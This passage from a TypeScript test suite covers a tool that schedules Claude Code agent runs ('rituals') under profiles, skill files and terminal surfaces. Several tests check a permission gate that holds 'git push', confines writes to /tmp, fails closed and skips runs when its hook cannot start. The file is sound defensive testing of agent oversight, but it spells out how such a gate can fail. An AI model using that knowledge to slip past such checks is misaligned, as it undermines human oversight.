  assert.deepEqual(report.projects[0]?.behind, { checkout: join(SANDBOX, `${project}-checkout`), unchecked: "branch main has no upstream" });
});

test("a marker that does not parse skips every ritual as marker-invalid, with file:line, and fails the batch", async () => {
  const project = "rd-v3-invalid";
  const dir = v3Checkout(project);
  await batchAt(project, BEFORE_AT);
  writeFileSync(join(dir, ".darius.toml"), `${v3Marker(project, "")}bogus = 1\n`);
  const { code, report } = await batchAt(project, AFTER_AT);
  const entry = ritualsOf(report)[0];
  assert.deepEqual([entry?.action, entry?.reason], ["skipped", "marker-invalid"], JSON.stringify(report));
  assert.match(entry?.detail ?? "", /\.darius\.toml:\d+/u);
  assert.equal(code, 1);
  assert.equal(linesOf(project, "run.started").length, 0);
});

test("a ritual whose skill file is not in the checkout skips as skill-missing; with the file it runs", async () => {
  const project = "rd-v3-skill";
  const dir = v3Checkout(project, { skill: false });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const missing = await batchAt(project, AFTER_AT);
  const entry = ritualsOf(missing.report)[0];
  assert.deepEqual([entry?.action, entry?.reason], ["skipped", "skill-missing"], JSON.stringify(missing.report));
  assert.match(entry?.detail ?? "", /\.claude\/skills\/daily\/SKILL\.md/u);
  assert.equal(missing.code, 1);
  assert.equal(linesOf(project, "run.started").length, 0);
  mkdirSync(join(dir, ".claude", "skills", "daily"), { recursive: true });
  writeFileSync(join(dir, ".claude", "skills", "daily", "SKILL.md"), "---\nname: daily\ndescription: d\n---\n");
  const found = await batchAt(project, AFTER_AT);
  assert.equal(ritualsOf(found.report)[0]?.end, "complete", JSON.stringify(found.report));
});

test("a failing skip, skill-missing, makes the batch fail", async () => {
  const project = "rd-v3-skill-missing-fails";
  v3Checkout(project, { skill: false });
  const { code, report } = await batchAt(project, AFTER_AT);
  assert.equal(ritualsOf(report)[0]?.reason, "skill-missing");
  assert.equal(report.ok, false, "a failing skip");
  assert.equal(code, 1);
});

test("run.started records skill_hash, the sha256 of SKILL.md; run show prints it; sync does not take it for a blob", async () => {
  const project = "rd-v3-skill-hash";
  const dir = v3Checkout(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { report } = await batchAt(project, AFTER_AT);
  assert.equal(ritualsOf(report)[0]?.end, "complete", JSON.stringify(report));
  const started = linesOf(project, "run.started")[0];
  const expected = sha256Hex(readFileSync(join(dir, ".claude", "skills", "daily", "SKILL.md")));
  assert.equal(started?.skill_hash, expected);
  assert.equal(started?.skill_sha, undefined);
  const shown = await runCli(runCommand, ["show", String(started?.run), "--project", project]);
  assert.match(shown.stdout, new RegExp(`^skill hash ${expected.slice(0, 12)}$`, "mu"));
  const json = JSON.parse((await runCli(runCommand, ["show", String(started?.run), "--project", project, "--json"])).stdout);
  assert.equal(json.skill_hash, expected);
  assert.equal(runDetail(project, String(started?.run))?.skillHash, expected, "the web API carries the full value");
});

test("the web run detail has no skill hash for a run that recorded none", () => {
  const project = "rd-no-skill-hash";
  const { run } = seedRunningRun(project, "report");
  assert.equal(runDetail(project, run)?.skillHash, null);
});

test("a run whose skill file cannot be read still starts, with no skill_hash", { skip: process.getuid?.() === 0 }, async () => {
  const project = "rd-v3-skill-unreadable";
  const dir = v3Checkout(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  // The file is there (the preflight stats it) but cannot be read.
  const file = join(dir, ".claude", "skills", "daily", "SKILL.md");
  chmodSync(file, 0o000);
  try {
    const { report } = await batchAt(project, AFTER_AT);
    assert.equal(ritualsOf(report)[0]?.end, "complete", JSON.stringify(report));
    assert.equal(linesOf(project, "run.started")[0]?.skill_hash, undefined);
  } finally {
    chmodSync(file, 0o644);
  }
});

test("a dirty skill folder skips only its ritual as skill-dirty and fails the batch; by hand it warns and runs", { skip: NO_GIT }, async () => {
  const project = "rd-v3-skill-dirty";
  const otherSkill = join(SANDBOX, `${project}-checkout`, ".claude", "skills", "other");
  mkdirSync(otherSkill, { recursive: true });
  writeFileSync(join(otherSkill, "SKILL.md"), "---\nname: other\ndescription: other\n---\nDo it.\n");
  const other = ['[rituals.other]', 'title = "Other"', 'cadence = "1d"', 'from = "2026-10-02"', 'at = "07:00"', 'skill = "other"', 'mode = "report"', 'may = ["Bash(date)"]'];
  const dir = v3Checkout(project, { git: true, extra: `\n${other.join("\n")}` });
  process.env.FAKE_CLAUDE_MODE = "complete";
  dirtyFile(dir, join(".claude", "skills", "daily", "SKILL.md"));
  const timer = await batchAt(project, AFTER_AT);
  const daily = ritualsOf(timer.report).find((entry) => entry.slug === "daily");
  assert.deepEqual([daily?.action, daily?.reason], ["skipped", "skill-dirty"], JSON.stringify(timer.report));
  assert.equal(daily?.detail, ".claude/skills/daily/ has uncommitted changes: commit or revert them");
  assert.equal(ritualsOf(timer.report).find((entry) => entry.slug === "other")?.end, "complete", "the other ritual still runs");
  assert.equal(timer.code, 1, "a failing skip");
  assert.match(formatReport(timer.report).join("\n"), /daily: skipped, skill-dirty/u);
  // An untracked file in the folder counts too, in a dry run as well.
  commitAll(dir, "commit the skill");
  writeFileSync(join(dir, ".claude", "skills", "daily", "notes.md"), "draft\n");
  const dry = await batchAt(project, AFTER_AT, { isDryRun: true });
  assert.equal(ritualsOf(dry.report).find((entry) => entry.slug === "daily")?.reason, "skill-dirty", JSON.stringify(dry.report));
  const hand = await batchAt(project, AFTER_AT, { only: "daily", now: {} });
  const ran = ritualsOf(hand.report)[0];
  assert.equal(ran?.end, "complete", JSON.stringify(hand.report));
  assert.ok((ran?.warnings ?? []).includes(".claude/skills/daily/ has uncommitted changes; this run uses them"), JSON.stringify(ran));
  assert.equal(linesOf(project, "run.started").length, 2);
});

test("skill-dirty is a failing skip with its own detail in the alert", () => {
  const entry: ProjectEntry = { project: "acme-web", syncBefore: "", syncAfter: "", rituals: [{ slug: "daily", action: "skipped", reason: "skill-dirty", detail: ".claude/skills/daily/ has uncommitted changes: commit or revert them" }] };
  const [alert] = skipAlerts(entry, { date: "2026-10-02", host: "host-a" });
  assert.equal(alert?.title, "daily did not start: skill-dirty");
  assert.match(alert?.body ?? "", /\.claude\/skills\/daily\/ has uncommitted changes/u);
  assert.equal(FAILING_SKIPS.has("skill-dirty"), true);
});

test("a store ritual that a v3 marker does not name is skipped as not-in-marker, quietly, exit 0", async () => {
  const project = "rd-v3-unmanaged";
  v3Checkout(project);
  seedRitual(project, { slug: "stray" });
  const { code, report } = await batchAt(project, AFTER_AT);
  const stray = ritualsOf(report).find((entry) => entry.slug === "stray");
  assert.deepEqual([stray?.action, stray?.reason], ["skipped", "not-in-marker"], JSON.stringify(report));
  assert.equal(code, 0, "a quiet skip");
  assert.equal(linesOf(project, "run.started").length, 1, "the repo ritual still runs");
});

test("a retired repo ritual named again is not revived; run-due reports the warning in JSON and text", async () => {
  const project = "rd-v3-revive";
  const dir = v3Checkout(project);
  await batchAt(project, BEFORE_AT);
  const full = readFileSync(join(dir, ".darius.toml"), "utf8");
  writeFileSync(join(dir, ".darius.toml"), full.slice(0, full.indexOf("[rituals.daily]")));
  const gone = await batchAt(project, BEFORE_AT);
  assert.deepEqual(gone.report.projects[0]?.warnings, undefined);
  writeFileSync(join(dir, ".darius.toml"), full);
  const back = await batchAt(project, AFTER_AT);
  assert.deepEqual(back.report.projects[0]?.warnings, ["daily was retired; use a new slug"]);
  assert.deepEqual(ritualsOf(back.report), [], "a retired ritual does not run");
  assert.match(formatReport(back.report, "digest").join("\n"), /! rd-v3-revive: daily was retired; use a new slug/u);
});

// --- gate preflight ------------------------------------------------------------------

test("policy-check --preflight decides as usual but always denies and writes nothing", async () => {
  const project = "pc-preflight";
  const { policyFile } = seedRunningRun(project, "act");
  const result = await runCli(policyCheckCommand, ["--policy", policyFile, "--preflight"], bashHook("git push"));
  assert.equal(result.code, 2);
  assert.match(JSON.parse(result.stdout).hookSpecificOutput.permissionDecisionReason, /darius policy: preflight\./u);
  assert.equal(linesOf(project, "run.held").length, 0, "a preflight never holds the run");

  const broken = await runCli(policyCheckCommand, ["--policy", join(SANDBOX, "missing.json"), "--preflight"], bashHook("date"));
  assert.deepEqual([broken.code, broken.stdout], [1, ""], "a preflight reports the error instead of denying");
  assert.match(broken.stderr, /missing\.json does not exist/u);

  const badRegex = join(SANDBOX, `${project}-bad-regex.json`);
  writeFileSync(badRegex, JSON.stringify({ ...JSON.parse(readFileSync(policyFile, "utf8")), hold: ["(unclosed"] }));
  const regex = await runCli(policyCheckCommand, ["--policy", badRegex, "--preflight"], bashHook("date"));
  assert.equal(regex.code, 1, "a hold regex that does not compile fails the preflight");
  const live = await runCli(policyCheckCommand, ["--policy", badRegex], bashHook("date"));
  assert.equal(live.code, 2, "outside a preflight the same error denies");
});

test("policy-check fails closed on an unknown harness and reads a gate scope from policy.json", async () => {
  const project = "pc-scope";
  const { policyFile, run } = seedRunningRun(project, "act");
  const unknown = await runCli(policyCheckCommand, ["--policy", policyFile, "--harness", "nope"], bashHook("date"));
  assert.equal(unknown.code, 2);
  assert.match(unknown.stdout, /unknown harness \\"nope\\"/u);

  const full = join(SANDBOX, `${project}-full.json`);
  writeFileSync(full, JSON.stringify({ ...JSON.parse(readFileSync(policyFile, "utf8")), gate: "full" }));
  const write = await runCli(policyCheckCommand, ["--policy", full], JSON.stringify({ tool_name: "Write", tool_input: {} }));
  assert.equal(write.code, 2);
  assert.match(write.stdout, /write files only under \/tmp \(Write without a path\).*Do not retry it/u);
  assert.equal(linesOf(project, "run.held").length, 0, "a deny outside the policy does not hold the run");
  const push = await runCli(policyCheckCommand, ["--policy", full], bashHook("git push"));
  assert.equal(push.code, 2);
  assert.equal(linesOf(project, "run.held")[0]?.run, run, "a hold pattern still holds it");

  const bad = join(SANDBOX, `${project}-bad.json`);
  writeFileSync(bad, JSON.stringify({ ...JSON.parse(readFileSync(policyFile, "utf8")), gate: "everything" }));
  const refused = await runCli(policyCheckCommand, ["--policy", bad], bashHook("date"));
  assert.equal(refused.code, 2);
  assert.match(refused.stdout, /gate must be/u);
});

test("a gate that cannot start skips the ritual as gate-broken before any run exists", async () => {
  const project = "rd-gate-broken";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  // bin/darius execs $DARIUS_BUN when it is set: a missing one is a hook that
  // cannot start (exit 127), which Claude Code would let through.
  process.env.DARIUS_BUN = join(SANDBOX, "no-such-bun");
  try {
    const { code, report } = await runDueJson(project);
    assert.equal(code, 1, "a broken gate fails the batch");
    assert.equal(report.ok, false);
    const entry = ritualsOf(report)[0];
    assert.equal(entry?.action, "skipped", JSON.stringify(report));
    assert.equal(entry?.reason, "gate-broken");
    assert.match(entry?.detail ?? "", /the gate exited 127/u);
    assert.equal(linesOf(project, "run.started").length, 0);
    assert.deepEqual(readdirSync(join(openProject(project).root, "runs")), [], "the run dir is removed");
  } finally {
    delete process.env.DARIUS_BUN;
  }

  const again = await runDueJson(project);
  assert.equal(ritualsOf(again.report)[0]?.end, "complete", "a working gate runs the ritual again");
});

test("preflightGate refuses a gate that allows the synthetic call or does not start", () => {
  const env = { PATH: process.env.PATH ?? "" };
  assert.match(preflightGate([join(SANDBOX, "missing-gate")], claudeHarness, env) ?? "", /the gate did not run/u);
  assert.match(preflightGate([BASH, "-c", "exit 0"], claudeHarness, env) ?? "", /allowed the preflight call/u);
  assert.match(preflightGate([BASH, "-c", "exit 1"], claudeHarness, env) ?? "", /the gate exited 1/u);
  assert.equal(preflightGate([BASH, "-c", 'cat >/dev/null; echo "{\\"deny\\":1}"; exit 2'], claudeHarness, env), undefined);
});

test("preflightGate reads a gate that exits without reading stdin by its exit code, not as did-not-run", () => {
  // A payload larger than the pipe buffer makes the write fail with EPIPE every time on Node.
  const bulky = { ...claudeHarness, preflightPayload: "x".repeat(1 << 20) };
  const env = { PATH: process.env.PATH ?? "" };
  assert.match(preflightGate([BASH, "-c", "exit 0"], bulky, env) ?? "", /allowed the preflight call/u);
  assert.match(preflightGate([BASH, "-c", "exit 1"], bulky, env) ?? "", /the gate exited 1/u);
  assert.match(preflightGate([join(SANDBOX, "missing-gate")], bulky, env) ?? "", /the gate did not run/u);
});

// --- profiles ------------------------------------------------------------------------

interface ProfiledEntry {
  slug: string;
  action: string;
  reason?: string;
  detail?: string;
  run?: string;
  end?: string;
  profile?: string;
  harness?: string;
  surface?: string;
  warnings?: string[];
}

async function addProfile(name: string, flags: string[]): Promise<void> {
  const result = await runCli(profileCommand, ["add", name, ...flags]);
  assert.equal(result.code, 0, result.stderr);
}

test("a store profile with skipped permissions: the flag, the every-tool gate and gate scope full reach the run", async () => {
  await addProfile("rd-skip", ["--model", "opus", "--effort", "medium", "--permissions", "skip"]);
  const project = "rd-profile-skip";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-skip" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await runDueJson(project);
  assert.equal(code, 0, JSON.stringify(report));
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.end, "complete");
  assert.equal(entry?.profile, "rd-skip");
  assert.equal(entry?.harness, "claude");
  assert.equal(entry?.surface, "headless");
  const run = entry?.run ?? "";
  const argv = fakeArgv(run);
  assert.equal(argv.includes("--dangerously-skip-permissions"), true);
  assert.deepEqual(flagValues(argv, "--effort"), ["medium"]);
  assert.deepEqual(flagValues(argv, "--model"), ["haiku"], "the ritual's own model overrides the profile's");
  const runDir = join(openProject(project).root, "runs", run);
  assert.equal(JSON.parse(readFileSync(join(runDir, "policy.json"), "utf8")).gate, "full");
  assert.equal(JSON.parse(readFileSync(join(runDir, "settings.json"), "utf8")).hooks.PreToolUse[0].matcher, "*");
});

test("a ritual naming a profile nobody defines is skipped as profile-invalid and fails the batch", async () => {
  const project = "rd-profile-ghost";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "ghost" } });
  const { code, report } = await runDueJson(project);
  assert.equal(code, 1);
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.reason, "profile-invalid", JSON.stringify(report));
  assert.match(entry?.detail ?? "", /profile "ghost" is not defined/u);
  assert.equal(linesOf(project, "run.started").length, 0);
});

test("a profile that asks for the herdr surface runs headless and says so", async () => {
  await addProfile("rd-herdr", ["--surface", "herdr"]);
  const project = "rd-profile-herdr";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-herdr" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const dry = await runDueJson(project, ["--dry-run"]);
  assert.equal(ritualsOf(dry.report)[0]?.action, "would-start");
  const { code, report } = await runDueJson(project);
  assert.equal(code, 0, JSON.stringify(report));
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.surface, "headless");
  assert.match(entry?.warnings?.[0] ?? "", /^surface-fallback: /u);
  const warned: RitualEntry = { slug: "heartbeat", action: "started", end: "complete", run: "r", warnings: entry?.warnings ?? [] };
  const text = formatReport({ ok: true, date: "d", host: "h", dryRun: false, projects: [{ project, syncBefore: "", syncAfter: "", rituals: [warned] }], errors: [] } satisfies BatchReport);
  assert.match(text.join("\n"), /warning: surface-fallback/u);
});

test("profile add refuses a reserved arg and a bad effort; set replaces and clears fields", async () => {
  await assert.rejects(runCli(profileCommand, ["add", "rd-bad", "--arg=--settings=/tmp/x.json"]), /args may not contain --settings=/u);
  await assert.rejects(runCli(profileCommand, ["add", "rd-bad", "--arg"]), /--arg needs a value/u);
  await assert.rejects(runCli(profileCommand, ["add", "rd-bad", "--effort", "extreme"]), /claude takes effort/u);
  await addProfile("rd-edit", ["--model", "opus", "--arg=--verbose"]);
  const set = await runCli(profileCommand, ["set", "rd-edit", "--model", "", "--arg", "", "--effort", "high", "--json"]);
  assert.equal(set.code, 0, set.stderr);
  const updated = JSON.parse(set.stdout).updated;
  assert.equal(updated.model, undefined);
  assert.equal(updated.args, undefined);
  assert.equal(updated.effort, "high");
  const list = JSON.parse((await runCli(profileCommand, ["list", "--json"])).stdout);
  assert.ok(list.profiles.some((profile: { slug: string }) => profile.slug === "rd-edit"));
});

test("a repo's .darius.toml picks the default profile and overrides store fields", async () => {
  await addProfile("rd-repo", ["--model", "opus", "--effort", "low"]);
  const project = "rd-profile-repo";
  linkedCheckout(project, 'v = 2\nmax_mode = "report"\n[profiles.rd-repo]\neffort = "high"\nargs = ["--verbose"]\n[defaults]\nritual = "rd-repo"\n');
  seedRitual(project, { policy: { mode: "report", may: ["Bash(darius *)", "Bash(date)"], hold: ["git push"] } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await runDueJson(project);
  assert.equal(code, 0, JSON.stringify(report));
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.profile, "rd-repo");
  const argv = fakeArgv(entry?.run ?? "");
  assert.deepEqual(flagValues(argv, "--model"), ["opus"], "from the store");
  assert.deepEqual(flagValues(argv, "--effort"), ["high"], "the repo overrides the store");
  assert.ok(argv.includes("--verbose"), "args from the repo");
});

// --- the herdr surface -----------------------------------------------------------------

function herdrCalls(): string[] {
  const file = join(FAKE_HERDR_DIR, "calls");
  return existsSync(file) ? readFileSync(file, "utf8").trim().split("\n") : [];
}

/** Runs `fn` with the fake herdr on, a fast poll, and a clean call log. */
async function withFakeHerdr<T>(opts: { status?: string; graceMs?: number; startBlocked?: boolean; keepAgents?: boolean }, fn: () => Promise<T>): Promise<T> {
  writeFileSync(join(FAKE_HERDR_DIR, "calls"), "");
  if (opts.keepAgents !== true) {
    rmSync(join(FAKE_HERDR_DIR, "agents"), { force: true });
    rmSync(join(FAKE_HERDR_DIR, "tab-count"), { force: true });
  }
  rmSync(join(FAKE_HERDR_DIR, "shell-ready"), { force: true });
  if (opts.startBlocked === true) writeFileSync(join(FAKE_HERDR_DIR, "start-blocked"), "");
  else rmSync(join(FAKE_HERDR_DIR, "start-blocked"), { force: true });
  writeFileSync(join(FAKE_HERDR_DIR, "status"), opts.status ?? "working");
  process.env.DARIUS_HERDR = FAKE_HERDR;
  process.env.DARIUS_HERDR_POLL_MS = "50";
  process.env.DARIUS_HERDR_WAIT_GRACE_MS = String(opts.graceMs ?? 600_000);
  try {
    return await fn();
  } finally {
    process.env.DARIUS_HERDR = join(SANDBOX, "no-herdr");
    delete process.env.DARIUS_HERDR_POLL_MS;
    delete process.env.DARIUS_HERDR_WAIT_GRACE_MS;
  }
}

test("herdr surface: a tab in darius-runs, the harness started with its interactive argv, the run completes; the tab stays until the ritual has a newer run", async () => {
  await addProfile("rd-watch", ["--surface", "herdr"]);
  const project = "rd-herdr-watch";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-watch" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await withFakeHerdr({}, () => runDueJson(project));
  assert.equal(code, 0, JSON.stringify(report));
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.surface, "herdr");
  assert.equal(entry?.end, "complete");
  assert.deepEqual(entry?.warnings?.[0], NO_KEY_WARNING, "no key: the plan login, with its one warning");
  assert.match(entry?.warnings?.[1] ?? "", /^herdr-env: an unboxed plan run in a herdr tab gets the herdr server's environment/u, "and the warning that darius cannot drop ANTHROPIC_API_KEY in the tab");
  const run = entry?.run ?? "";
  const calls = herdrCalls();
  assert.ok(calls.includes("workspace create --label darius-runs --cwd " + openProject(project).root + " --no-focus"), calls.join("\n"));
  const tabCreate = calls.find((line) => line.startsWith("tab create")) ?? "";
  assert.match(tabCreate, new RegExp(`--env DARIUS_RUN=${run} `, "u"));
  assert.match(tabCreate, /--label heartbeat [0-9a-z]{6} /u);
  assert.equal(calls.filter((line) => line.startsWith("agent start")).length, 2, "a busy pane is retried until its shell is ready");
  const start = calls.find((line) => line.startsWith("agent start")) ?? "";
  assert.match(start, new RegExp(`^agent start ${agentName(run)} --kind claude --pane w9:p2 --timeout \\d+ -- `, "u"));
  assert.equal(start.includes(" -p "), false, "interactive: no print mode");
  assert.match(start, /--append-system-prompt-file /u);
  assert.match(calls.find((line) => line.startsWith("agent prompt")) ?? "", new RegExp(`Run ritual heartbeat now\\. Run id ${run}\\.`, "u"));
  assert.equal(calls.some((line) => line.startsWith("tab close")), false, "a finished run's tab stays open");
  assert.deepEqual(JSON.parse(readFileSync(join(openProject(project).root, "runs", run, "herdr.json"), "utf8")).tabs, ["w9:t2"]);

  await withFakeHerdr({}, () => runDueJson(project));
  assert.equal(herdrCalls().includes("tab close w9:t2"), false, "no newer run of the ritual and under 48 hours: the tab stays");
  assert.equal(existsSync(join(openProject(project).root, "runs", run, "herdr.json")), true);

  const newer = ulid();
  appendLine(openProject(project), { who: "test", type: "run.started", item: "ritual/heartbeat", run: newer });
  appendLine(openProject(project), { who: "test", type: "run.completed", item: "ritual/heartbeat", run: newer, outcome: "complete", findings_sha: null });
  await withFakeHerdr({}, () => runDueJson(project));
  assert.ok(herdrCalls().includes("tab close w9:t2"), "a newer run of the ritual closes it");
  assert.equal(existsSync(join(openProject(project).root, "runs", run, "herdr.json")), false);
});

test("herdr surface: an agent blocked right after the first message holds the run with a question naming the tab (0.124.1: it counts as a dialog)", async () => {
  await addProfile("rd-watch-idle", ["--surface", "herdr"]);
  const project = "rd-herdr-idle";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-watch-idle" } });
  process.env.FAKE_CLAUDE_MODE = "silent";
  const { report } = await withFakeHerdr({ status: "blocked", graceMs: 100 }, () => runDueJson(project));
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.end, "held", JSON.stringify(report));
  const held = linesOf(project, "run.held");
  assert.equal(held.length, 1);
  assert.match(JSON.stringify(held[0]?.questions), /the harness waits at a startup dialog in herdr tab \\"heartbeat [0-9a-z]{6}\\"/u);
  assert.equal(held[0]?.who, `herdr:${entry?.run ?? ""}`);
});

test("herdr surface: a resume starts its agent under a new name in a new tab, and both tabs close later (0.66.0)", async () => {
  await addProfile("rd-watch-resume", ["--surface", "herdr"]);
  const project = "rd-herdr-resume";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-watch-resume" } });
  process.env.FAKE_CLAUDE_MODE = "silent";
  const { report } = await withFakeHerdr({ status: "blocked", graceMs: 100 }, () => runDueJson(project));
  const run = ritualsOf(report)[0]?.run ?? "";
  assert.equal(ritualsOf(report)[0]?.end, "held", JSON.stringify(report));
  assert.equal((await runCli(runCommand, ["answer", run, "1", "go on", "--project", project])).code, 0);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const resumed = await withFakeHerdr({ keepAgents: true }, () => runCli(runCommand, ["resume", run, "--project", project, "--json"]));
  assert.equal(resumed.code, 0, resumed.stdout + resumed.stderr);
  const start = herdrCalls().find((line) => line.startsWith("agent start")) ?? "";
  assert.match(start, new RegExp(`^agent start ${agentName(run, 2)} `, "u"), "the second launch has its own name");
  assert.equal(agentName(run, 2), `d-${run.toLowerCase()}-r2`);
  const file = join(openProject(project).root, "runs", run, "herdr.json");
  assert.deepEqual(JSON.parse(readFileSync(file, "utf8")).tabs, ["w9:t2", "w9:t3"], "both tabs are kept");
  const newer = ulid();
  appendLine(openProject(project), { who: "test", type: "run.started", item: "ritual/heartbeat", run: newer });
  appendLine(openProject(project), { who: "test", type: "run.completed", item: "ritual/heartbeat", run: newer, outcome: "complete", findings_sha: null });
  await withFakeHerdr({}, () => runDueJson(project));
  assert.ok(herdrCalls().includes("tab close w9:t2") && herdrCalls().includes("tab close w9:t3"), herdrCalls().join("\n"));
  assert.equal(existsSync(file), false);
});

test("agentName: d-<run> first, then a -r<n> suffix that is never cut; the run part is cut to 32", () => {
  const run = "01K6ABCDEFGHJKMNPQRSTVWXYZ";
  assert.equal(agentName(run), `d-${run.toLowerCase()}`);
  assert.equal(agentName(run, 1), agentName(run));
  assert.equal(agentName(run, 3), `d-${run.toLowerCase()}-r3`);
  assert.equal(agentName(run, 10).length, 32);
  assert.ok(agentName(run, 10).endsWith("-r10"));
  assert.equal(agentName(run, 123).length, 32);
  assert.ok(agentName(run, 123).endsWith("-r123"), "the suffix stays; the run part is cut");
});

test("run resume --dry-run is a usage error: a resume has no dry run", async () => {
  await assert.rejects(runCli(runCommand, ["resume", "01RUN", "--dry-run", "--project", "rd-resume-dry"]), /run resume has no dry run/u);
});

test("herdr surface: a run past its timeout fails and its tab is closed; an agent that exits fails the run", async () => {
  await addProfile("rd-watch-slow", ["--surface", "herdr"]);
  const slow = "rd-herdr-slow";
  seedRitual(slow, { policy: { ...HEARTBEAT_POLICY, profile: "rd-watch-slow" } });
  process.env.FAKE_CLAUDE_MODE = "silent";
  const timedOut = await withFakeHerdr({}, () => runDueJson(slow, ["--timeout", "0.3"]));
  const entry: ProfiledEntry | undefined = ritualsOf(timedOut.report)[0];
  assert.equal(entry?.end, "failed", JSON.stringify(timedOut.report));
  assert.ok(herdrCalls().includes("tab close w9:t2"));
  const blob = JSON.parse(getBlobText(openProject(slow), String(linesOf(slow, "run.completed")[0]?.findings_sha)) ?? "{}");
  assert.match(blob.reason, /was stopped after the run timeout/u);

  const gone = "rd-herdr-gone";
  seedRitual(gone, { policy: { ...HEARTBEAT_POLICY, profile: "rd-watch-slow" } });
  const exited = await withFakeHerdr({ status: "gone" }, () => runDueJson(gone));
  assert.equal(ritualsOf(exited.report)[0]?.end, "failed");
  const goneBlob = JSON.parse(getBlobText(openProject(gone), String(linesOf(gone, "run.completed")[0]?.findings_sha)) ?? "{}");
  assert.match(goneBlob.stderr_tail, /the agent exited/u);
});

test("herdr surface: a harness blocked at a startup dialog gets its first message once someone answers", async () => {
  await addProfile("rd-watch-trust", ["--surface", "herdr"]);
  const project = "rd-herdr-trust";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-watch-trust" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const answered = setTimeout(() => writeFileSync(join(FAKE_HERDR_DIR, "status"), "idle"), 400);
  const { code, report } = await withFakeHerdr({ status: "blocked", startBlocked: true }, () => runDueJson(project));
  clearTimeout(answered);
  assert.equal(code, 0, JSON.stringify(report));
  assert.equal(ritualsOf(report)[0]?.end, "complete");
  const calls = herdrCalls();
  const startAt = calls.findIndex((line) => line.startsWith("agent start"));
  const promptAt = calls.findIndex((line) => line.startsWith("agent prompt"));
  assert.ok(calls.slice(startAt, promptAt).some((line) => line.startsWith("agent get")), "it waited for the agent before the prompt");
});

test("herdr surface: a startup dialog nobody answers holds the run, and the tab stays open", async () => {
  const project = "rd-herdr-trust-held";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-watch-trust" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { report } = await withFakeHerdr({ status: "blocked", startBlocked: true, graceMs: 150 }, () => runDueJson(project));
  assert.equal(ritualsOf(report)[0]?.end, "held", JSON.stringify(report));
  assert.match(JSON.stringify(linesOf(project, "run.held")[0]?.questions), /waits at a startup dialog in herdr tab/u);
  assert.equal(herdrCalls().some((line) => line.startsWith("agent prompt")), false);
  assert.equal(herdrCalls().some((line) => line.startsWith("tab close")), false);
});

// --- the hc surface (0.133.0) -----------------------------------------------------------

function hcCalls(): FakeHcCall[] {
  const file = join(FAKE_HC_DIR, "calls.jsonl");
  return existsSync(file) ? readFileSync(file, "utf8").trim().split("\n").filter((line) => line !== "").map((line): FakeHcCall => JSON.parse(line)) : [];
}

/** Runs `fn` with the fake hc on (it starts the fake claude from the terminal's argv), a fast poll, and a clean call log. */
async function withFakeHc<T>(opts: { states?: string[]; graceMs?: number }, fn: () => Promise<T>): Promise<T> {
  writeFileSync(join(FAKE_HC_DIR, "calls.jsonl"), "");
  writeFileSync(join(FAKE_HC_DIR, "spawn"), "");
  writeFileSync(join(FAKE_HC_DIR, "states"), `${(opts.states ?? ["live:working"]).join("\n")}\n`);
  process.env.FAKE_HC_DIR = FAKE_HC_DIR;
  process.env.DARIUS_HC = FAKE_HC;
  process.env.DARIUS_HC_POLL_MS = "50";
  process.env.DARIUS_HC_WAIT_GRACE_MS = String(opts.graceMs ?? 600_000);
  try {
    return await fn();
  } finally {
    process.env.DARIUS_HC = join(SANDBOX, "no-hc");
    delete process.env.DARIUS_HC_POLL_MS;
    delete process.env.DARIUS_HC_WAIT_GRACE_MS;
  }
}

test("a profile that asks for the hc surface runs headless where hc is missing, and says so", async () => {
  await addProfile("rd-hc-missing", ["--surface", "hc"]);
  const project = "rd-profile-hc";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-hc-missing" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await runDueJson(project);
  assert.equal(code, 0, JSON.stringify(report));
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.surface, "headless");
  assert.match(entry?.warnings?.[0] ?? "", /^surface-fallback: hc is not installed here \(.*\); ran headless$/u);
});

test("hc surface: the harness starts in an hc terminal with its first message in the argv and the run variables in env; the run completes; the terminal stays until the ritual has a newer run", async () => {
  await addProfile("rd-hc", ["--surface", "hc"]);
  const project = "rd-hc-watch";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-hc" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await withFakeHc({}, () => runDueJson(project));
  assert.equal(code, 0, JSON.stringify(report));
  const entry: ProfiledEntry | undefined = ritualsOf(report)[0];
  assert.equal(entry?.surface, "hc");
  assert.equal(entry?.end, "complete");
  assert.deepEqual(entry?.warnings, [NO_KEY_WARNING], "no key: the plan login, with its one warning");
  const run = entry?.run ?? "";
  const started = hcCalls().find((call) => call.method === "terminal.run");
  const argv = started?.params.argv ?? [];
  // An unboxed plan run: `env -u` drops the login variables of the hc core's environment first.
